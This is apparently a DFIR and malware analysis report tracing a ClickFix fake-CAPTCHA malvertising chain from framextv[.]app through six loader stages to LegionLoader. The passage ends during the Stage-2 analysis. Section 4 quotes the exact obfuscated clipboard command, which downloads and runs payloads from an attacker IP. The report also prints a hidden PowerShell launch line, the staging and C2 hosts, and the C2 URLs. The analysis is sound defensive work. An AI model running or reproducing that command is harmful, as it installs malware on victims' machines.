# DFIR Incident Investigation & Malware Analysis Report: ClickFix Malvertising Chain via framextv[.]app Delivering LegionLoader (Satacom / CurlyGate)

**Case ID:** `CASE-2026-12-19-CLICKFIX-FRAMEXTV`  
**Classification:** TLP:AMBER+STRICT (Internal SOC / DFIR / Threat Intelligence)  
**Date Completed:** 2026-12-19 (UTC)  
**Analyst Role:** Principal DFIR Investigator & Adversary Emulation Specialist (Sentinel-0x)  
**Primary Alert Context:** CrowdStrike Falcon EDR Alert involving ClickFix social engineering originating from `framextv[.]app`  
**Attributed Malware Family:** **LegionLoader** (aliases: **Satacom**, **CurlyGate**)  
**Overall Analytic Confidence (ICD 203 / Admiralty Standard):** **High Confidence** (all 6 delivery/payload stages statically unpacked and independently triangulated via browser telemetry, decrypted HTTPS traffic, isolated dynamic detonation, EVTX/Sysmon/PowerShell 4104 logs, ProcMon, and Volatility 3 memory forensics)

---

## 1. Executive Summary

On 2026-12-19, an end-to-end Digital Forensics and Incident Response (DFIR) investigation and isolated malware analysis lab reconstruction was performed following a CrowdStrike Falcon EDR ClickFix alert referencing the streaming website `framextv[.]app`. Using a hardened, network-isolated VMware Workstation FLARE-VM (`DESKTOP-HS743MH`, Windows 10 Pro x64 Build 19045.2965) instrumented with Sysmon v15.22, Windows Security 4688 command-line auditing, PowerShell Script Block Logging (Event ID 4104), Process Monitor, Dumpcap (`SSLKEYLOGFILE`), FakeNet-NG, and Volatility 3, the complete attack chain was captured live, statically unpacked across six obfuscation/encryption layers, and dynamically verified in strict host-only network isolation.

### Key Findings (Ground-Truth Summary)

1. **Initial Access via Malvertising TDS (`framextv[.]app` -> Ad-Maven -> Fake Cloudflare ClickFix):**
   - `framextv[.]app` (registered 2026-12-18 via Hostinger, fronted by Cloudflare, with non-Cloudflare OVH origin/edge servers identified via Certificate Transparency logs) embeds **Ad-Maven** popunder Traffic Distribution System (TDS) scripts (`d7oc8z3lu6svo.cloudfront[.]net/?lzcod=1736074` and `1736075`) alongside anti-inspection protection (`disable-devtool`).
   - User interaction ("Watch Now") triggers a 4-hop TDS redirect chain (`werefilledwit[.]org` -> `tcliktrc[.]online` -> `mangatrafficpro[.]pics` -> `8v1mow.otakumediaconsult[.]bond`) that presents a fraudulent Cloudflare Turnstile "Verify you are human" page and silently hijacks the Windows clipboard with a 222-byte obfuscated `cmd.exe` command.

2. **Six-Stage Execution & Anti-Analysis Architecture:**
   - **Stage-1 (CMD + PowerShell Nibble Loader):** Abuses environment variable slicing (`%w%%s%` = `curl`, `%SystemRoot:~-1,1%` = `s`) and **decimal IPv4 notation** (`1578783670` = `94.26.83[.]182`, AS207043, DE) to fetch `tak.txt` and `J68.ps1` (592 KB dictionary nibble-encoded PowerShell) into `%TEMP%` and execute hidden PowerShell (`-w h -nop -ep bypass -File J68.ps1`).
   - **Stage-2 (WPF Decoy + AES-256-CBC Loader):** Displays a realistic dark-mode WPF decoy window titled `CloudTrust Auth` ("Cloudflare - Verifying you are human") while compiling an in-memory C# P/Invoke wrapper (`KF4771`) via `Add-Type` (`csc.exe` -> `cvtres.exe`), hiding the console, downloading `http://94.26.83[.]182/yrjrs/trjtr.bba` (8.33 MB), decrypting it with AES-256-CBC, and launching it via `VirtualAlloc`/`VirtualProtect`/`CreateThread`.
   - **Stage-3 (x64 PIC XTEA Loader):** Position-independent shellcode resolving APIs via CRC32 hashing (`0xEDB88320`) and decrypting an 8.32 MB PE payload via 32-round XTEA.
   - **Stage-4 (Bloated MinGW-w64 Crypter):** 8.32 MB PE64 masquerading as `Routine Viewer Pro` (`Schemafresh Logic`) with a 7.7 MB bloated `.text` section designed to stall automated static analyzers (`capa`/`floss`), 2 TLS callbacks, a 37-state dispatcher, and `CreateThreadpoolWork` calling a 3-byte `jmp rdx` trampoline (`0x14004cb70`).
   - **Stage-5 (Reflective Shellcode with VMware Anti-VM & AES-256-CBC + Byte Reversal):** Queries `HKLM\System\CurrentControlSet\Enum\PCI\VEN_15AD&DEV_0405...` (VMware SVGA II) and exits cleanly (`Exit Status: 0`) if virtualized. On bare-metal hosts (or when bypassed), decrypts Stage-6 using CryptoAPI `CALG_AES_256` followed by full buffer byte reversal.
   - **Stage-6 (Final Payload - LegionLoader / Satacom / CurlyGate):** Unpacked 500,736-byte MSVC PE64 binary compiled `2026-12-14 21:46:41 UTC` (5 days prior to alert). Directly observed beaconing over HTTPS `POST /nfront.php` to **`goldeneggnovato[.]com`** (`45.155.69[.]216`, NL) using a hardcoded legacy Vivaldi User-Agent (`Chrome/114.0.0.0 ... Vivaldi/5.3.2679.68`) and 188-byte Base64-encoded encrypted check-in telemetry. Static capabilities confirm modular payload delivery (`msiexec.exe /i`, `.msi`, `.exe`, `powershell`), AMSI patching (`AmsiScanBuffer`/`AmsiScanString`), process hollowing targets (`RuntimeBroker.exe`, `explorer.exe`, `ilasm.exe`, `csc.exe`), and `RunOnce` persistence.

### Risk Triage & Prioritization (CVSS v4.0 + EPSS + CISA SSVC)

Because ClickFix exploits human-assisted execution rather than a single software CVE, operational risk is evaluated across the intrusion vector and modular loader impact:

| Triage Framework | Assessment / Score | Justification |
| :--- | :--- | :--- |
| **CVSS v4.0 Equivalent Threat Vector** | `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:A/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H` (Base **8.7 High** / Threat **High** - active exploitation in the wild) | Network-delivered malvertising requiring active user interaction (`Win+R` / Paste / Enter) resulting in arbitrary user-context code execution, credential/cookie theft via follow-on stealers, and potential enterprise lateral movement. |
| **EPSS Contextual Equivalent** | **> 90% Active Exploitation Likelihood (30-day window)** | ClickFix fake CAPTCHA campaigns distributing LegionLoader/Lumma/HijackLoader are among the highest-frequency active initial-access vectors observed across enterprise SOCs in 2025-2026 (Threat Intelligence context). |
| **CISA SSVC Decision** | **ACT (Immediate Priority)** | Exploitation: **Active**; Automatable: **No (User-Assisted)**; Technical Impact: **Total** (arbitrary code execution + modular stealer/RAT loader); Mission Prevalence: **High** (any workstation with browser + `cmd.exe`/`powershell.exe` + `Win+R`). |

### Epistemic Separation of Evidence Categories

Throughout this report, findings are strictly classified into four categories:
- **[OBSERVED]:** Directly recorded in lab artifacts (decrypted PCAP, Chrome SQLite, Sysmon/Security/PowerShell EVTX, ProcMon CSV, FakeNet-NG captures, Volatility 3 memory dumps, unpacked binaries).
- **[ANALYST INTERPRETATION]:** Technical deduction directly derived from disassembly, deobfuscation, and behavioral correlation of observed artifacts.
- **[THREAT INTEL ENRICHMENT]:** Passive external context (WHOIS, passive DNS, Certificate Transparency logs, urlscan.io historical scans, public malware family taxonomy for LegionLoader/Satacom).
- **[UNVERIFIED HYPOTHESIS]:** Plausible follow-on actions (e.g., specific secondary stealer payload returned by live C2 `goldeneggnovato[.]com/nfront.php`) that were intentionally not fetched live from C2 to preserve OPSEC and containment.

---

## 2. Incident Overview

### Incident Background
CrowdStrike Falcon EDR generated an alert indicating ClickFix-style execution associated with user navigation to `framextv[.]app`. The objective of this investigation was to validate whether `framextv[.]app` actively serves a ClickFix lure, capture the complete malvertising redirect chain and clipboard payload, unpack every obfuscation and encryption layer down to the final malware payload, reconstruct host/network/memory forensic artifacts in an isolated FLARE-VM lab, map validated behaviors to MITRE ATT&CK, and engineer verified detections for CrowdStrike Falcon, SIEM (Sigma), and YARA.

### The Diamond Model of Intrusion Analysis

| Diamond Vertex | Mapped Artifacts & Attributes | Classification |
| :--- | :--- | :--- |
| **Adversary** | Unattributed financially motivated eCrime actor / Traffic Affiliate operating ClickFix fake-CAPTCHA campaigns delivering **LegionLoader (Satacom / CurlyGate)** (typically monetized via Pay-Per-Install stealer/browser-hijacker delivery). | [THREAT INTEL ENRICHMENT] / [ANALYST INTERPRETATION] |
| **Capability** | 1. Ad-Maven malvertising popunder + FingerprintJS bot-evasion + JS XOR TDS redirector (`uWv8jXtaPqA5NJDddE38`).<br>2. Go-WASM-backed fake Cloudflare Turnstile clipboard hijacker.<br>3. 6-stage loader chain: CMD decimal-IP `curl` -> 16-word nibble PS -> WPF `CloudTrust Auth` decoy + `Add-Type` P/Invoke + AES-256-CBC -> PIC XTEA -> MinGW Threadpool crypter -> VMware SVGA Anti-VM + CryptoAPI AES-256-CBC + byte reversal -> **LegionLoader PE64** (HC-128, AMSI bypass, hollowing, `RunOnce`). | [OBSERVED] |
| **Infrastructure** | - **Entry Site:** `framextv[.]app` (Cloudflare `104.21.43[.]247`, `172.67.190[.]168`; OVH edges `51.79.84[.]18`, `57.129.186[.]224`)<br>- **Ad-Maven TDS:** `d7oc8z3lu6svo.cloudfront[.]net`, `werefilledwit[.]org`, `dyetcannotc[.]org`, `onsukultinpoint[.]org`, `ukankingwithea[.]com`, `ghabovethec[.]info`<br>- **ClickFix TDS & Lure:** `tcliktrc[.]online`, `mangatrafficpro[.]pics`, `8v1mow.otakumediaconsult[.]bond`, `d3gzvoml0v92ql.cloudfront[.]net`<br>- **Payload Staging:** `94.26.83[.]182` (decimal `1578783670`, AS207043 DEDIK SERVICES LIMITED, DE)<br>- **Stage-6 C2:** `goldeneggnovato[.]com` -> `45.155.69[.]216` (`NL-PSB-HOSTING` / Rapid Seedbox, NL) | [OBSERVED] / [THREAT INTEL ENRICHMENT] |
| **Victim** | Enterprise Windows 10/11 desktop endpoints browsing unauthorized movie-streaming sites via standard browsers (reconstructed in lab on Windows 10 Pro x64 `DESKTOP-HS743MH`, user `ft`). | [OBSERVED] |
| **Meta-Features** | **Technology:** Windows `cmd.exe`, native Windows `curl.exe`, PowerShell 5.1 / .NET `csc.exe`, WPF, WinHTTP, CryptoAPI. **Timestamp Window:** `framextv[.]app` registered `2026-12-18`, LegionLoader compiled `2026-12-14`, live capture & detonation `2026-12-19`. | [OBSERVED] / [THREAT INTEL ENRICHMENT] |

### Lockheed Martin Cyber Kill Chain Mapping

| Kill Chain Phase | Observed / Reconstructed Activity | Status in Lab |
| :--- | :--- | :--- |
| **1. Reconnaissance** | Client-side browser fingerprinting via FingerprintJS, Facebook/Google/YouTube login-state favicon checks, `disable-devtool`, and public IP geolocation checks (`icanhazip.com`, `ident.me`, `ipecho.net`) to filter out headless bots and security sandboxes. | [OBSERVED] |
| **2. Weaponization** | Construction of 6-stage polymorphic/encrypted payload pipeline (`J68.ps1` -> `trjtr.bba` -> MinGW crypter -> VMware anti-VM shellcode -> LegionLoader PE64 compiled 2026-12-14). | [OBSERVED] |
| **3. Delivery** | Ad-Maven malvertising popunder on `framextv[.]app` redirecting through 4 TDS hops to fake Cloudflare Turnstile page on `8v1mow.otakumediaconsult[.]bond`, injecting 222-byte CMD command into clipboard. | [OBSERVED] |
| **4. Exploitation** | Human-assisted execution (ClickFix social engineering, MITRE T1204.004): victim pastes clipboard command into Windows Run (`Win+R`) or `cmd.exe` and executes it. | [OBSERVED] |
| **5. Installation** | Staging `tak.txt` and `J68.ps1` in `%TEMP%`, reflective in-memory execution across Stages 2-5, unpacking LegionLoader PE64 (contains static capabilities for `RunOnce` persistence and process hollowing). | [OBSERVED] / [STATIC CAPABILITY] |
| **6. Command & Control (C2)** | Direct HTTPS `POST /nfront.php` check-in to `goldeneggnovato[.]com` (`45.155.69[.]216`) with 188-byte Base64-encoded encrypted host fingerprint and hardcoded Vivaldi UA. | [OBSERVED] (Sinkholed via FakeNet-NG) |
| **7. Actions on Objectives** | LegionLoader awaits encrypted C2 tasking to deploy secondary `.msi`/`.exe`/PowerShell payloads (historically info-stealers / browser hijackers) via `msiexec.exe` or hollowed system processes. | [UNVERIFIED HYPOTHESIS] (Contained by FakeNet-NG) |

---

## 3. Environment and Scope

### Investigation Scope & Safety Boundaries
- **Host Isolation Invariant:** Zero direct HTTP/HTTPS connections were initiated from the Linux analyst workstation to malicious, malvertising, or C2 endpoints. Passive DNS/WHOIS/CT lookups were performed via standard OSINT channels; all live web browsing (`Phase 2`) and safe Stage-1/Stage-3 sample retrieval occurred strictly inside a hardened FLARE-VM with host-guest isolation enabled; all payload execution (`Phase 3` & `Phase 5`) occurred strictly inside a **`hostonly` network-isolated** FLARE-VM with **FakeNet-NG** intercepting all DNS/HTTP/HTTPS traffic.
- **ISO/IEC 27037 Evidence Preservation:** All raw captured ZIP bundles, samples, and unpacked binaries are stored under `<CASE_DIR>/`, cryptographically hashed in [SHA256SUMS.txt](./SHA256SUMS.txt), and original evidence archives in `evidence/` are locked read-only (`chmod a-w`).

### FLARE-VM Readiness Assessment & Hardening Summary
Prior to Phase 2, the FLARE-VM (`<HOME>/flare/flare.vmx`) was recovered from a prior host crash (5 stale `.lck` directories removed, reverted cleanly to baseline snapshot `fresh flare sysmon`), audited ([phase1_readiness_audit.txt](./phase1_readiness_audit.txt)), and hardened ([phase1_telemetry_hardening.txt](./phase1_telemetry_hardening.txt)):

| Component | Baseline / Hardened Configuration | Forensic Rationale |
| :--- | :--- | :--- |
| **Guest OS & Hostname** | Windows 10 Pro 64-bit Build 19045.2965 (`DESKTOP-HS743MH`), user `ft`, TZ `UTC+7` (`N. Central Asia Standard Time`) | Matches standard enterprise Windows 10 target surface; all report timestamps normalized to UTC. |
| **Resources** | 4 vCPU, 2048 MB RAM (deliberately retained to prevent OOM on 7.1 GiB host), 51.33 GB free disk | Stable operation under concurrent FakeNet-NG, ProcMon, Dumpcap, and Sysmon capture. |
| **VMX Isolation Hardening** | Disabled `isolation.tools.copy.disable`, `paste.disable`, `dnd.disable`, `hgfs.disable`, `setGUIOptions.enable` (backup: `<CASE_DIR>/scripts/flare.vmx.pre_hardening.bak`) | Eliminates host-guest clipboard leakage and shared-folder escape vectors during ClickFix clipboard hijacking and detonation. |
| **Network Isolation** | `ethernet0.connectionType = "nat"` during Phase 2 lure capture ONLY; switched to `"hostonly"` (`clickfix-isolated-ready`) before any detonation | Prevents accidental C2 callback or victim notification during dynamic analysis. |
| **Host Telemetry** | Sysmon64 v15.22 (256 MB log), Security Audit `Process Creation` (`Success and Failure`) + `ProcessCreationIncludeCmdLine_Enabled=1` (64 MB), PowerShell ScriptBlockLogging=1, ModuleLogging=`*`, Transcription=1 (64 MB) | Guarantees capture of full obfuscated/deobfuscated PowerShell script blocks (EID 4104), process trees (Sysmon 1 & Security 4688), DNS (Sysmon 22), and file drops (Sysmon 11). |
| **Session Architecture** | `AutoAdminLogon` enabled for `ft`; two-session `vmrun` design (non-interactive elevated session for monitors/collection; `-interactive` medium-integrity session for browser/victim detonation) | Prevents UAC prompts on monitors while accurately emulating realistic non-headless interactive desktop execution. |

### Reusable FLARE-VM Snapshot Inventory
All 8 VMware snapshots are preserved in `<HOME>/flare/` for repeatable SOC training, purple-team validation, or rule regression testing:

| Snapshot Name | Network Mode | Memory Image (`.vmem`) | Purpose |
| :--- | :--- | :--- | :--- |
| `fresh flare sysmon` | NAT | No | Original pre-investigation FLARE-VM with Sysmon64 installed. |
| `clickfix-clean-hardened` | NAT | No | Hardened VMX + Security 4688/PS 4104/Sysmon telemetry enabled. |
| `clickfix-clean-interactive` | NAT | No | Clean hardened VM with `AutoAdminLogon` active for interactive browser/GUI sessions. |
| `clickfix-isolated-ready` | **Host-Only** | No | Air-gapped detonation baseline (recommended rollback point for testing new ClickFix samples). |
| `clickfix-post-detonation` | **Host-Only** | `flare-Snapshot11.vmem` (2.0 GB) | Live memory state immediately after Run-1 full ClickFix chain detonation. |
| `clickfix-stage6-live` | **Host-Only** | `flare-Snapshot12.vmem` (2.0 GB) | Live memory state immediately after Run-2 direct Stage-6 LegionLoader detonation. |

---

## 4. Initial Access (`framextv[.]app` to ClickFix Lure)

### Passive OSINT & Infrastructure Discovery ([THREAT INTEL ENRICHMENT])
Passive DNS, WHOIS/RDAP, Certificate Transparency (Certspotter), and historical urlscan.io queries (`<CASE_DIR>/evidence/phase2_dns_whois.txt`, `<CASE_DIR>/evidence/phase2_ip_whois.txt`) established:
- **Domain Registration:** `framextv[.]app` was newly registered on **`2026-12-18T08:20:33Z`** via `HOSTINGER operations, UAB` (IANA ID 1636) — less than 24 hours before the alert.
- **DNS & Reverse Proxy:** Resolves to Cloudflare (`104.21.43[.]247`, `172.67.190[.]168`, NS `jason.ns.cloudflare.com` / `harleigh.ns.cloudflare.com`, `TXT "v=spf1 -all"`).
- **Mirror Domain:** Historical urlscan.io telemetry (`2026-12-19T04:59:38Z`) showed `framextv[.]xyz` redirecting directly to `framextv[.]app`.
- **Exposed Non-Cloudflare Edge/Origin Infrastructure:** Certspotter CT logs revealed subdomains `api.framextv[.]app`, `edge1.framextv[.]app` -> **`51.79.84[.]18`** (`vps-0ce5a15e.vps.ovh.ca`), and `edge2.framextv[.]app` -> **`57.129.186[.]224`** (`vps-ab664811.vps.ovh.net`, OVH AS16276).

### Website Client-Side Malvertising & Anti-Inspection Analysis ([OBSERVED])
Inspection of `framextv[.]app` HTML and Vite JS chunks (`index-aDj7TPog.js`, `config-ChSXXHr3.js`, `Player-CTC5qVij.js`, `AppDownloadPage-BiqE0QGd.js`) revealed two critical mechanisms:
1. **Anti-Analysis (`disable-devtool`):** `index-aDj7TPog.js` integrates `disable-devtool` configured with `url: "about:blank"`. During initial automated browser attempts using Chrome DevTools Protocol (`Runtime.enable`), the page detected DevTools inspection and immediately redirected to `about:blank`.
2. **Embedded Ad-Maven Popunder TDS Scripts:** The application dynamically injects two Ad-Maven scripts hosted on Amazon CloudFront:
   - `//d7oc8z3lu6svo.cloudfront[.]net/?lzcod=1736074` (`framex_site_ad_script`, 451,481 B, SHA-256 `81891437132876c01de82ec2ee8a8b2fc23ea402639644cb16e664a59aa1e772`)
   - `//d7oc8z3lu6svo.cloudfront[.]net/?lzcod=1736075` (`framex_embed_ad_script`, 210,262 B, SHA-256 `abccd644bd029e7381f329cf5aa99e0397903ee792bb0dc76e103e6fa50a135b`), referencing campaign ID `1737899`.

### Evasion-Aware Live Capture & Decrypted TDS Redirect Chain ([OBSERVED])
Headless Chrome (`--headless=new`) was fingerprinted by Ad-Maven's embedded FingerprintJS module, causing the TDS to abort redirection (`undefined`). Switching to a **genuine non-headless interactive Windows Chrome session** inside `clickfix-clean-interactive` with `SSLKEYLOGFILE` and `dumpcap` bypassed both `disable-devtool` and FingerprintJS, capturing full decrypted TLS/HTTP2 traffic, Chrome `History` SQLite records, screenshots, and the exact hijacked clipboard payload (`phase2_real_bundle.zip`):

| Step | UTC Time (Chrome History / PCAP) | URL / Host (Defanged) | Resolved IP | Mechanism Observed |
| :--- | :--- | :--- | :--- | :--- |
| **1** | `2026-12-19 10:33:02` | `https://framextv[.]app/` | `104.21.43[.]247` | Streaming portal loads Ad-Maven `lzcod=1736074` & `1736075`. Runs FingerprintJS + Facebook/Google/YouTube login-favicon checks + telemetry calls to `ukankingwithea[.]com`, `dyetcannotc[.]org/popunder.gif`, `onsukultinpoint[.]org`, `ghabovethec[.]info`. |
| **2** | `2026-12-19 10:33:17` | `https://werefilledwit[.]org/VlVRdk5pNiJLGjslAzgZLmAJRC0XAwlHFwwyBxQrACU9NAg9czAUOmtldwQrMmhgUD07aGBAaD1odwBzZ3ti` | `18.64.37[.]9` | User clicks "Watch Now" (`<CASE_DIR>/extracted/phase2_real/phase2_real/01_home_loaded.png` -> `<CASE_DIR>/extracted/phase2_real/phase2_real/02_after_click1_watchnow.png`); Ad-Maven opens popunder tab to TDS hop 1. |
| **3** | `2026-12-19 10:33:20` | `https://tcliktrc[.]online/hxLP4VX2?...&creative_id=842310&ad_campaign_id=835207&source=1736074&os=windows_10` | `104.21.28[.]103` | Ad-network click tracker issues HTTP `307 Temporary Redirect` profiling OS (`windows_10`) and source ID (`1736074`). |
| **4** | `2026-12-19 10:33:20` | `https://mangatrafficpro[.]pics/indexindouble.php?subid=dcj5qrl0mq3c73eccj30&source={source}&flow_id=44` | `104.21.72[.]100` | Serves 1,206-byte JS redirector (`indexindouble.php`) that XOR-decrypts the next destination URL using hardcoded key `uWv8jXtaPqA5NJDddE38`. |
| **5** | `2026-12-19 10:33:21` | `https://8v1mow.otakumediaconsult[.]bond/?nIShKtsfcU63S` | `172.67.207[.]41` | Delivers zstd-compressed ClickFix landing page (542,870 B decompressed) + `/assets/f.js` (38,307 B) + embedded Go WASM (`globalThis.fs`). Fetches external IP via `icanhazip.com`, `whatismyip.akamai.com`, `ipecho.net`, `seeip.org`, `tnedi.me`, `ident.me` and lure image `d3gzvoml0v92ql.cloudfront[.]net/cd4e1f567d2c1978.jpeg` (`52.85.231[.]195`). |

### Fake Cloudflare ClickFix Lure & Captured Clipboard Payload ([OBSERVED])
On `8v1mow.otakumediaconsult[.]bond`, the page displays a convincing spoofed Cloudflare security verification screen (`cloudflare.com`, fake Ray ID `v13mjcggvch28y8o`, "Verify you are human") instructing the user to click the checkbox, press `Win+R`, press `Ctrl+V`, and press `Enter` (`<CASE_DIR>/extracted/phase2_real/phase2_real/03_after_click2_center.png`). Upon interaction, JavaScript silently writes the following exact **222-byte command** to the Windows clipboard:

```bat
set "__VS_WIN_64BIT=true"& set s=rl& set w=cu& cd %tmp%&& call %w%%s% -sLo %tmp%\tak.txt 1578783670/58?h2p4ME&& call %w%%s% -sLo %tmp%\J68.ps1 1578783670/59?h2p4ME&& for /f "delim%SystemRoot:~-1,1%=" %i in (tak.txt) do %i
```

---

## 5. Attack Chain Reconstruction

### End-to-End Execution Flow Diagram

```text
[Victim Browser: chrome.exe]
  |
  +-> https://framextv[.]app/ (Ad-Maven lzcod=1736074/1736075 + disable-devtool)
       |  [User clicks "Watch Now"]
       +-> werefilledwit[.]org -> tcliktrc[.]online (HTTP 307)
            -> mangatrafficpro[.]pics (JS XOR key: uWv8jXtaPqA5NJDddE38)
            -> 8v1mow.otakumediaconsult[.]bond/?nIShKtsfcU63S (Go WASM + Fake Cloudflare)
                |  [Clipboard Hijack + User Win+R -> Ctrl+V -> Enter]
                v
[STAGE-1a: cmd.exe (PID 4396)]
  |-- set w=cu & set s=rl -> call %w%%s% (curl.exe)
  |-- Decimal IP: 1578783670 == 94.26.83[.]182 (AS207043, DE)
  |-- [PID 6452] curl.exe -sLo %TEMP%\tak.txt http://94.26.83[.]182/58?h2p4ME
  |-- [PID 472]  curl.exe -sLo %TEMP%\J68.ps1 http://94.26.83[.]182/59?h2p4ME
  |-- for /f "delims=" %i in (tak.txt) do %i
       |
       v
[STAGE-1b: powershell.exe (PID 644) -w h -nop -ep bypass -File J68.ps1]
  |-- Decodes 592 KB 16-word dictionary nibble blob -> 24,844 B Stage-2 PS (EID 4104)
  |-- Executes via CreateDelegate([Func[string, scriptblock]])
       |
       v
[STAGE-2: In-Memory PowerShell (Oaiajfwnvn + WPF Decoy)]
  |-- Displays dark-mode WPF GUI "CloudTrust Auth" ("Cloudflare", #F38020, 2s timer)
  |-- Add-Type compiles C# P/Invoke KF4771:
  |     +-> [PID 996]  csc.exe /noconfig /fullpaths @"%TEMP%\0vuvzfdl.cmdline"
  |     +-> [PID 6480] cvtres.exe -> compiles %TEMP%\0vuvzfdl.dll
  |-- Hides console window (GetConsoleWindow / GetAncestor / ShowWindow SW_HIDE)
  |-- HTTP GET http://94.26.83[.]182/yrjrs/trjtr.bba (8,327,792 B)
  |-- AES-256-CBC decrypts trjtr.bba -> VirtualAlloc(RW) -> VirtualProtect(RWX) -> CreateThread
       |
       v
[STAGE-3: In-Memory x64 PIC Shellcode (stage3_decrypted.bin, 8,327,760 B)]
  |-- PEB walk + CRC32 API hashing (poly 0xEDB88320)
  |-- 32-round XTEA decrypts 0x7f0400 bytes at offset 0xe50
  |-- Reflectively maps Stage-4 PE64 into memory
       |
       v
[STAGE-4: Bloated MinGW-w64 PE64 Crypter (stage4_unpacked.exe, 8,324,096 B)]
  |-- Spoofed VersionInfo: "Routine Viewer Pro" / "Schemafresh Logic"
  |-- 7.7 MB bloated .text + 2 TLS callbacks + 37-state dispatcher (0x140768450)
  |-- CreateThreadpoolWork / SubmitThreadpoolWork -> trampoline 0x14004cb70 (jmp rdx)
       |
       v
[STAGE-5: Reflective Shellcode (stage5_rdx_*.bin, 569,344 B)]
  |-- Anti-VM check (0x8961f): queries HKLM\...\PCI\VEN_15AD&DEV_0405 (VMware SVGA)
  |     +-- [In Run-1 FLARE-VM: VMware detected -> returns 1 -> clean Exit Status 0]
  |-- [On Bare-Metal / Bypassed]: CryptoAPI CALG_AES_256 decrypt + full byte-reversal
  |-- Reflectively maps Stage-6 PE64 into memory
       |
       v
[STAGE-6: LegionLoader / Satacom / CurlyGate (stage6_final_malware.exe, 500,736 B)]
  |-- [Run-2 Direct Detonation, PID 5056]
  |-- Loads Winhttp.dll & DPAPI.DLL; collects system/locale/firmware info
  |-- DNS Query (Sysmon EID 22): goldeneggnovato[.]com (real IP: 45.155.69[.]216, NL)
  |-- HTTPS POST /nfront.php (Hardcoded Vivaldi 5.3.2679.68 UA, 188-byte Base64 body)
  |-- Modular Capabilities (Static FLOSS/CAPA): AMSI bypass, process hollowing
  |   (RuntimeBroker/explorer/ilasm/csc), msiexec.exe /i, RunOnce persistence
```

### Verified Run-1 Process Tree (Sysmon Event ID 1, UTC)

```text
2026-12-19 11:09:19.226Z  cmd.exe (PID 4396, PPID 4916) [DESKTOP-HS743MH\ft]
  |-- 11:09:19.360Z  curl.exe (PID 6452, PPID 4396)
  |     Cmd: curl -sLo C:\Users\ft\AppData\Local\Temp\tak.txt 1578783670/58?h2p4ME
  |-- 11:09:19.404Z  curl.exe (PID 472, PPID 4396)
  |     Cmd: curl -sLo C:\Users\ft\AppData\Local\Temp\J68.ps1 1578783670/59?h2p4ME
  +-- 11:09:19.852Z  powershell.exe (PID 644, PPID 4396)
        Cmd: powershell.exe -w h -nop -ep bypass -File J68.ps1
        +-- 11:09:26.225Z  csc.exe (PID 996, PPID 644)
              Cmd: "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe" /noconfig /fullpaths @"C:\Users\ft\AppData\Local\Temp\0vuvzfdl.cmdline"
              +-- 11:09:26.404Z  cvtres.exe (PID 6480, PPID 996)
                    Cmd: C:\Windows\Microsoft.NET\Framework64\v4.0.30319\cvtres.exe /NOLOGO /READONLY /MACHINE:IX86 "/OUT:...\RES7922.tmp" "...\CSCB597EBA217E64A33B9B580A6B8FF65.TMP"
```

---

## 6. Technical Analysis (Stages 1 through 5)

### Stage-1a: Obfuscated CMD & Decimal IP Staging (`tak.txt`)
- **Command-Line Obfuscation Breakdown ([OBSERVED]):**
  - `set "__VS_WIN_64BIT=true"` — benign-looking decoy environment variable mimicking Visual Studio build scripts.
  - `set s=rl& set w=cu` + `call %w%%s%` — dynamically reconstructs `curl` at execution time to evade naive substring EDR rules matching `curl` in `cmd.exe`.
  - `"delim%SystemRoot:~-1,1%="` — extracts the final character of `C:\Windows` (`s`) to reconstruct `"delims="`.
  - **Decimal IPv4 Encoding:** `1578783670` converts via `(1578783670 >> 24) & 0xFF` etc. to **`94.26.83.182`** (`DEDIK SERVICES LIMITED`, `DEDIK-IO-GERMANY-NETWORK-94-26-83-0-24`, AS207043, Germany). Windows `curl.exe` natively resolves integer IP addresses without generating any DNS query (zero Sysmon EID 22 telemetry).
- **Downloaded `tak.txt` (49 bytes, SHA-256 `e5b1eb9c0ecbf7dad633118e38eb6b4c48304e1cb8228d3f43ae9e38eb358f16`):**
  ```powershell
  powershell.exe -w h -nop -ep bypass -File J68.ps1
  ```

### Stage-1b: 16-Word Dictionary Nibble-Encoded PowerShell (`J68.ps1`)
- **File Metadata:** 592,016 bytes, SHA-256 `bc9b92728a4afc61360c2b36eef1b04c003ddd4f7ebe2020ba77ee4feac1c9b6`.
- **Decoding Logic ([OBSERVED]):** Contains an obfuscated string array mapping 16 obscure English/dictionary words (e.g., `vespertilionine`, `bedrenches`, `bewormed`, `autovaccine`, `headhunting`, `tattooists`, `unimboldened`, `zemindars`, `shabash`, `Gymnurinae`, `relaid`, etc.) to nibble indices `0x0..0xF` via `[Array]::IndexOf(...)`. Pairs of nibbles are combined with `(-shl 4) -bor` into UTF-8 bytes (`[System.Text.Encoding]::UTF8.GetString(...)`), producing the 24,844-byte Stage-2 script.
- **Stealth Invocation:** Rather than calling `Invoke-Expression` (`iex`), it resolves `[ScriptBlock]::Create` via reflection and executes it through `CreateDelegate([Func[string, scriptblock]])`.

### Stage-2: WPF `CloudTrust Auth` Decoy & AES-256-CBC Loader (`stage2_decoded.ps1`)
- **File Metadata:** 24,844 bytes decoded UTF-8, SHA-256 `4a74a0bac6425b478b41dbc7c51cc3a2771622b5cd974619624e4663306806ec`.
- **String Obfuscation:** Uses negative integer arrays (e.g., `@(-73688,-73653,-73653,...)`) shifted by a per-array constant offset to hide API names, XAML, URLs, and cryptographic parameters. Full deobfuscation produced `<CASE_DIR>/extracted/stage1_samples/stage2_fully_deobfuscated.ps1`.
- **Social Engineering Decoy GUI ([OBSERVED]):** Loads `PresentationFramework` via `Windows.Markup.XamlReader` and renders a dark-mode modal window titled **`CloudTrust Auth`** displaying Cloudflare branding, an orange `#F38020` progress bar (`DispatcherTimer` incrementing 0 to 100% over 2 seconds), and "Verifying you are human" to reassure the victim that the `Win+R` command was a legitimate browser check (captured live in `<CASE_DIR>/dynamic/screenshots/T12_post_gui.png`).
- **In-Memory Loader (`Oaiajfwnvn`):**
  1. Compiles C# class `KF4771` via `Add-Type` (spawning `csc.exe` -> `cvtres.exe` and emitting temporary `%TEMP%\<8char>.dll`), P/Invoking `VirtualAlloc`, `VirtualProtect`, `CreateThread`, `GetConsoleWindow`, `ShowWindow`, and `GetAncestor`.
  2. Hides the PowerShell console window (`ShowWindow(hWnd, 0)`).
  3. Downloads `http://94.26.83[.]182/yrjrs/trjtr.bba` (8,327,792 bytes).
  4. Decrypts `trjtr.bba` with **AES-256-CBC** (`System.Security.Cryptography.Aes`, `CipherMode::CBC`):
